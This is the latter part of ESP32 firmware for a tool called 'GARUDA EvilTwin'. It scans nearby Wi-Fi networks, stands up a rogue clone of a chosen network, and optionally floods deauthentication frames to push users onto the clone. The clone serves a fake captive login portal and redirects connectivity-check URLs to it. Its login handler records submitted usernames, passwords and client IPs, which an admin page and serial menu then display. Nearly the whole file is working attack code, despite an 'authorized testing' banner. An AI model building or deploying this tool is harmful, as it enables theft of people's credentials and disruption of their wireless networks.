    sel.innerHTML='<option value="">Select a network...</option>'+scanCache.map(function(n,i){
      return '<option value="'+i+'">'+esc(n.ssid||'(hidden)')+' · ch '+n.ch+' · '+n.rssi+' dBm · '+esc(n.enc)+'</option>';
    }).join('');
    document.getElementById('netRows').innerHTML=scanCache.length?scanCache.map(function(n,i){
      return '<tr><td>'+esc(n.ssid||'(hidden)')+'</td><td>'+n.ch+'</td><td>'+n.rssi+' dBm ('+fmt(n.rssi)+')</td><td>'+esc(n.enc)+'</td><td>'+esc(n.bssid)+'</td><td><button class="sel" onclick="pickIndex('+i+')">Use</button></td></tr>';
    }).join(''):'<tr><td colspan="6" class="empty">No networks found.</td></tr>';
    document.getElementById('msg').textContent='Found '+scanCache.length+' network(s).';
  }catch(e){document.getElementById('msg').textContent='Scan failed.';}
}
function pickIndex(i){
  var n=scanCache[i]; if(!n) return;
  document.getElementById('netSelect').value=String(i);
  document.getElementById('tSsid').value=n.ssid||'';
  document.getElementById('tCh').value=n.ch||1;
  document.getElementById('tBssid').value=n.bssid||'';
  document.getElementById('msg').textContent='Selected '+(n.ssid||'(hidden)')+' on channel '+n.ch+'. Enter the clone passphrase (optional) and start.';
}
function pickNet(){
  var i=document.getElementById('netSelect').value;
  if(i!=='') pickIndex(Number(i));
}
async function startAttack(){
  var ssid=document.getElementById('tSsid').value.trim();
  if(!ssid){document.getElementById('msg').textContent='Enter or pick a target SSID first.';return;}
  var body=new URLSearchParams();
  body.set('ssid',ssid);
  body.set('channel',document.getElementById('tCh').value||'1');
  body.set('bssid',document.getElementById('tBssid').value.trim());
  body.set('pass',document.getElementById('tPass').value);
  body.set('deauth',document.getElementById('tDeauth').checked?'1':'0');
  document.getElementById('msg').textContent='Starting EvilTwin clone...';
  try{
    var r=await fetch('/api/target',{method:'POST',headers:{'Content-Type':'application/x-www-form-urlencoded'},body:body.toString()});
    var d=await r.json();
    document.getElementById('msg').textContent=d.ok?'Starting clone of '+ssid+'. If you are connected to an AP that changes, reconnect to the new network.':'Error: '+(d.error||'failed');
  }catch(e){document.getElementById('msg').textContent='Request sent (AP is switching). Reconnect if needed.';}
}
async function stopAttack(){
  document.getElementById('msg').textContent='Stopping EvilTwin...';
  try{ await fetch('/api/stop',{method:'POST'}); }catch(e){}
  document.getElementById('msg').textContent='Stopped. Setup AP: EvilTwin-Setup (open).';
  setTimeout(loadStatus,900);
}
async function loadEntries(){
  try{
    var d=await (await fetch('/api/entries')).json();
    var rows=document.getElementById('entryRows');
    var list=(d.entries||[]).slice().reverse();
    rows.innerHTML=list.length?list.map(function(e){
      return '<tr><td>'+esc(e.user||'(empty)')+'</td><td>'+esc(e.pass||'')+'</td><td>'+esc(e.ip||'--')+'</td><td>'+up(e.ms)+'</td></tr>';
    }).join(''):'<tr><td colspan="4" class="empty">No captures yet.</td></tr>';
    document.getElementById('sEntries').textContent=list.length;
  }catch(e){}
}
async function clearEntries(){
  try{ await fetch('/api/entries?clear=1'); }catch(e){}
  loadEntries(); loadStatus();
}
loadStatus(); loadEntries(); scanNets();
setInterval(loadStatus,4000); setInterval(loadEntries,5000);
</script></body></html>)rawliteral";

/* ---------------- HTTP handlers ---------------- */
static void sendJsonOk() { server.send(200, "application/json", "{\"ok\":true}"); }

static void redirectPortal() {
  String url = "http://" + WiFi.softAPIP().toString() + "/";
  server.sendHeader("Location", url, true);
  server.send(302, "text/plain", "");
}

static void handleAdmin() {
  server.send_P(200, "text/html", ADMIN_HTML);
}

static void handlePortalRoot() {
  if (!attackActive) { handleAdmin(); return; }
  String page = FPSTR(PORTAL_HTML);
  page.replace("{{SSID}}", htmlEsc(targetSsid));
  server.send(200, "text/html", page);
}

static void handleLogin() {
  String u = server.arg("username");
  if (!u.length()) u = server.arg("email");
  if (!u.length()) u = server.arg("user");
  String p = server.arg("password");
  if (!p.length()) p = server.arg("pass");
  String ip = server.client().remoteIP().toString();
  if (u.length() || p.length()) addCred(u, p, ip);
  server.send_P(200, "text/html", SUCCESS_HTML);
}

static void handleApiStatus() {
  server.send(200, "application/json", buildStatusJson());
}

static void handleApiScan() {
  doScan();
  server.send(200, "application/json", buildWifiJson());
}

static void handleApiEntries() {
  if (server.hasArg("clear")) clearCreds();
  server.send(200, "application/json", buildCredsJson());
}

static void handleApiTarget() {
  String ssid = server.arg("ssid");
  String pass = server.arg("pass");
  String bssidStr = server.arg("bssid");
  int ch = server.hasArg("channel") ? server.arg("channel").toInt() : 0;
  bool de = true;
  if (server.hasArg("deauth")) {
    String dv = server.arg("deauth");
    dv.toLowerCase();
    de = !(dv == "0" || dv == "false" || dv == "off" || dv == "");
  }
  String idxArg = server.arg("index");
  uint8_t bssidBuf[6];
  bool hasBssid = false;

  if (idxArg.length() && isAllDigits(idxArg)) {
    int idx = idxArg.toInt();
    if (scanCount == 0) doScan();
    if (idx >= 0 && idx < scanCount) {
      ssid = scanList[idx].ssid;
      ch = scanList[idx].channel;
      memcpy(bssidBuf, scanList[idx].bssid, 6);
      hasBssid = true;
    }
  }
  if (ssid.length()) {
    if (scanCount == 0) doScan();
    uint8_t tmp[6];
    bool hb = false;
    int tch = ch;
    if (lookupScanSsid(ssid, tmp, &hb, &tch)) {
      if (!hasBssid) { memcpy(bssidBuf, tmp, 6); hasBssid = true; }
      if (ch < 1 || ch > 13) ch = tch;
    }
  }
  if (bssidStr.length()) {
    uint8_t tmp[6];
    if (parseMac(bssidStr, tmp)) { memcpy(bssidBuf, tmp, 6); hasBssid = true; }
  }
  ssid = cleanField(ssid, 32, true);
  if (!ssid.length()) {
    server.send(400, "application/json", "{\"ok\":false,\"error\":\"ssid required\"}");
    return;
  }
  if (ch < 1 || ch > 13) ch = 1;

  pendSsid = ssid;
  pendPass = pass;
  pendChannel = ch;
  pendHasBssid = hasBssid;
  if (hasBssid) memcpy(pendBssid, bssidBuf, 6);
  pendDeauth = de;
  pendingStart = true;
  pendingStop = false;
  pendingAt = millis() + 700;
  Serial.println("Pending EvilTwin start -> " + ssid + " ch " + String(ch));
  server.send(200, "application/json", "{\"ok\":true,\"pending\":true}");
}

static void handleApiStop() {
  pendingStart = false;
  pendingStop = true;
  pendingAt = millis() + 700;
  Serial.println("Pending EvilTwin stop");
  server.send(200, "application/json", "{\"ok\":true,\"pending\":true}");
}

static void setupServer() {
  if (serverStarted) return;
  server.on("/", HTTP_GET, handlePortalRoot);
  server.on("/login", HTTP_POST, handleLogin);
  server.on("/admin", HTTP_GET, handleAdmin);
  server.on("/api/status", HTTP_GET, handleApiStatus);
  server.on("/api/scan", HTTP_GET, handleApiScan);
  server.on("/api/entries", HTTP_GET, handleApiEntries);
  server.on("/api/target", HTTP_POST, handleApiTarget);
  server.on("/api/stop", HTTP_POST, handleApiStop);

  static const char *probes[] = {
    "/generate_204", "/gen_204", "/hotspot-detect.html", "/library/test/success.html",
    "/connecttest.txt", "/ncsi.txt", "/redirect", "/fwlink", "/captive",
    "/canonical.html", "/success.txt", "/kindle-wifi/wifistub.html"
  };
  for (size_t i = 0; i < sizeof(probes) / sizeof(probes[0]); i++) {
    server.on(probes[i], HTTP_GET, []() { redirectPortal(); });
  }
  server.onNotFound([]() {
    String uri = server.uri();
    if (uri == "/api" || uri.startsWith("/api/")) {
      server.send(404, "application/json", "{\"error\":\"not found\"}");
      return;
    }
    redirectPortal();
  });
  server.begin();
  serverStarted = true;
}

/* ---------------- serial CLI ---------------- */
static void printMenu() {
  Serial.println("\n+----------------------------------------------+");
  Serial.println("| GARUDA EVILTWIN v1.0 (authorized testing)    |");
  Serial.println("+----------------------------------------------+");
  Serial.println(" scan                  Nearby AP list");
  Serial.println(" json wifi             JSON_WIFI scan");
  Serial.println(" target <idx|SSID>     Pick target from scan");
  Serial.println(" pass <password>|open  Clone AP passphrase");
  Serial.println(" deauth on|off         Toggle deauth flood");
  Serial.println(" start | stop          Start attack / setup AP");
  Serial.println(" eviltwin status       Status summary");
  Serial.println(" json status           JSON telemetry");
  Serial.println(" entries               Captured credentials");
  Serial.println(" json entries          JSON credentials");
  Serial.println(" eviltwin clear        Clear captures");
  Serial.println(" eviltwin reset        Forget target + setup AP");
  Serial.println(" clientlist            Tracked client MACs");
  Serial.println(" reboot                Restart ESP32\n");
}

static void printStatusHuman() {
  Serial.println("Mode     : " + String(attackActive ? "EvilTwin ACTIVE" : "Setup AP"));
  Serial.println("Target   : " + (targetSsid.length() ? targetSsid : String("(none)")) +
                 " | ch " + String(targetChannel) +
                 " | bssid " + (haveTargetBssid ? macStr(targetBssid) : String("(unknown)")));
  Serial.println("Clone AP : " + String(attackActive ? targetSsid : String(SETUP_SSID)) +
                 " (" + (clonePass.length() ? "WPA2" : "OPEN") + ") @ " +
                 WiFi.softAPIP().toString());
  Serial.println("Deauth   : " + String(deauthEnabled ? "ON" : "OFF") +
                 " | clients tracked: " + String(clientCount) +
                 " | AP stations: " + String(WiFi.softAPgetStationNum()));
  Serial.println("Captures : " + String(credCount));
}

static void pickScanTarget(int idx) {
  if (idx < 0 || idx >= scanCount) {
    Serial.println("ERR: invalid scan index");
    return;
  }
  targetSsid = scanList[idx].ssid;
  targetChannel = scanList[idx].channel;
  memcpy(targetBssid, scanList[idx].bssid, 6);
  haveTargetBssid = true;
  saveConfig();
  Serial.println("OK: target = " + targetSsid + " | ch " + String(targetChannel) +
                 " | bssid " + macStr(targetBssid) + " | run 'start'");
}

static void setTargetArg(const String &argIn) {
  String a = argIn;
  a.trim();
  if (!a.length()) { Serial.println("ERR: usage: target <index|SSID>"); return; }
  if (scanCount == 0) doScan();
  if (isAllDigits(a)) {
    int idx = a.toInt();
    if (idx >= 0 && idx < scanCount) { pickScanTarget(idx); return; }
  }
  for (int i = 0; i < scanCount; i++) {
    if (scanList[i].ssid == a) { pickScanTarget(i); return; }
  }
  targetSsid = cleanField(a, 32, true);
  haveTargetBssid = false;
  memset(targetBssid, 0, 6);
  saveConfig();
  Serial.println("OK: target = " + targetSsid +
                 " (not in scan cache; BSSID unknown, using ch " + String(targetChannel) + ")");
}

static void handleSerialCmd(String cmd) {
  cmd.trim();
  if (cmd.length() == 0) return;
  String low = cmd;
  low.toLowerCase();

  if (low == "help" || low == "menu") {
    printMenu();
  } else if (low == "scan") {
    doScan();
    if (!scanCount) {
      Serial.println("(no networks found)");
    } else {
      for (int i = 0; i < scanCount; i++) {
        Serial.println("[" + String(i) + "] " + (scanList[i].ssid.length() ? scanList[i].ssid : String("(hidden)")) +
                       " | ch " + String(scanList[i].channel) +
                       " | " + String(scanList[i].rssi) + " dBm | " +
                       scanList[i].enc + " | " + macStr(scanList[i].bssid));
      }
    }
  } else if (low == "json wifi" || low == "scan wifi") {
    doScan();
    Serial.println("JSON_WIFI:" + buildWifiJson());
  } else if (low.startsWith("target ")) {
    setTargetArg(cmd.substring(7));
  } else if (low.startsWith("eviltwin target ")) {
    setTargetArg(cmd.substring(16));
  } else if (low == "open" || low == "pass open") {
    clonePass = "";
    saveConfig();
    Serial.println("OK: clone AP is OPEN");
  } else if (low.startsWith("pass ") || low.startsWith("password ")) {
    int off = low.startsWith("pass ") ? 5 : 9;
    String p = cleanField(cmd.substring(off), 63, false);
    if (p.length() < 8 || p.length() > 63) {
      Serial.println("ERR: passphrase must be 8-63 chars (or use 'open')");
    } else {
      clonePass = p;
      saveConfig();
      Serial.println("OK: clone AP passphrase set (" + String(clonePass.length()) + " chars)");
    }
  } else if (low == "deauth on") {
    deauthEnabled = true;
    saveConfig();
    if (attackActive) startSniffer();
    Serial.println("OK: deauth ON");
  } else if (low == "deauth off") {
    deauthEnabled = false;
    saveConfig();
    if (attackActive) stopSniffer();
    Serial.println("OK: deauth OFF");
  } else if (low == "start" || low == "eviltwin start") {
    if (!targetSsid.length()) {
      Serial.println("ERR: no target. Use 'scan' then 'target <index|SSID>'.");
      return;
    }
    if (!haveTargetBssid) {
      doScan();
      uint8_t b[6];
      bool hb = false;
      int ch = targetChannel;
      if (lookupScanSsid(targetSsid, b, &hb, &ch)) {
        memcpy(targetBssid, b, 6);
        haveTargetBssid = true;
        targetChannel = ch;
        saveConfig();
      }
    }
    configureAndStart(targetSsid, haveTargetBssid ? targetBssid : nullptr,
                      targetChannel, clonePass, deauthEnabled);
  } else if (low == "stop" || low == "eviltwin stop") {
    stopAttack();
  } else if (low == "status" || low == "eviltwin status") {
    printStatusHuman();
    Serial.println("JSON_EVILTWIN:" + buildStatusJson());
  } else if (low == "json status") {
    Serial.println("JSON_STATUS:" + buildStatusJson());
    Serial.println("JSON_EVILTWIN:" + buildStatusJson());
  } else if (low == "json entries" || low == "eviltwin entries") {
    Serial.println("JSON_EVILTWIN_ENTRIES:" + buildCredsJson());
  } else if (low == "entries" || low == "creds" || low == "eviltwin creds") {
    if (!credCount) {
      Serial.println("(no captures)");
    } else {
      int start = (credCount < MAX_CREDS) ? 0 : credNext;
      for (int k = 0; k < credCount; k++) {
        int i = (start + k) % MAX_CREDS;
        Serial.println("[" + String(k) + "] " + creds[i].user + " | " + creds[i].pass +
                       " | " + creds[i].ip + " | " + String(creds[i].ms) + "ms");
      }
    }
  } else if (low == "eviltwin clear" || low == "clear" || low == "eviltwin entries clear") {
    clearCreds();
    Serial.println("OK: captures cleared");
  } else if (low == "eviltwin reset" || low == "reset") {
    prefs.remove("ssid");
    prefs.remove("pass");
    prefs.remove("ch");
    prefs.remove("hasbssid");
    prefs.remove("bssid");
    targetSsid = "";
    clonePass = "";
    haveTargetBssid = false;
    targetChannel = 1;
    stopAttack();
    Serial.println("OK: target forgotten, back to setup AP");
  } else if (low == "clientlist" || low == "clients") {
    if (!clientCount) {
      Serial.println("(no clients tracked)");
    } else {
      unsigned long now = millis();
      for (int i = 0; i < clientCount; i++) {
        Serial.println(macStr(clients[i].mac) + " | last seen " +
                       String((now - clients[i].lastSeen) / 1000) + "s ago");
      }
    }
  } else if (low == "reboot") {
    ESP.restart();
  } else {
    Serial.println("ERR: unknown command. Type 'help'.");
  }
}

static void ledTick() {
  unsigned long now = millis();
  unsigned long interval = !attackActive ? 1000 : (deauthEnabled ? 90 : 400);
  if (now - lastLedMs < interval) return;
  lastLedMs = now;
  ledState = !ledState;
  digitalWrite(LED_PIN, ledState ? HIGH : LOW);
}

void setup() {
  pinMode(LED_PIN, OUTPUT);
  digitalWrite(LED_PIN, LOW);

  Serial.begin(115200);
  delay(200);
  Serial.println("\n=== GARUDA EvilTwin v1.0 — authorized testing only ===");

  prefs.begin("garuda-et", false);
  loadConfig();
  loadCreds();

  WiFi.mode(WIFI_AP_STA);
  esp_read_mac(origApMac, ESP_MAC_WIFI_SOFTAP);

  if (targetSsid.length()) {
    if (!haveTargetBssid) {
      doScan();
      uint8_t b[6];
      bool hb = false;
      int ch = targetChannel;
      if (lookupScanSsid(targetSsid, b, &hb, &ch)) {
        memcpy(targetBssid, b, 6);
        haveTargetBssid = true;
        targetChannel = ch;
        saveConfig();
      }
    }
    configureAndStart(targetSsid, haveTargetBssid ? targetBssid : nullptr,
                      targetChannel, clonePass, deauthEnabled);
  } else {
    startSetupAp();
  }

  setupServer();
  Serial.println("Type 'help' for commands.");
}

void loop() {
  gNow = millis();
  if (dnsStarted) dns.processNextRequest();
  if (serverStarted) server.handleClient();

  if (pendingStart && (int32_t)(millis() - pendingAt) >= 0) {
    pendingStart = false;
    configureAndStart(pendSsid, pendHasBssid ? pendBssid : nullptr,
                      pendChannel, pendPass, pendDeauth);
  }
  if (pendingStop && (int32_t)(millis() - pendingAt) >= 0) {
    pendingStop = false;
    stopAttack();
  }

  deauthTick();
  ledTick();

  while (Serial.available()) {
    char c = (char)Serial.read();
    if (c == '\n' || c == '\r') {
      if (serialBuf.length()) {
        handleSerialCmd(serialBuf);
        serialBuf = "";
      }
    } else if (serialBuf.length() < 200) {
      serialBuf += c;
    }
  }
}
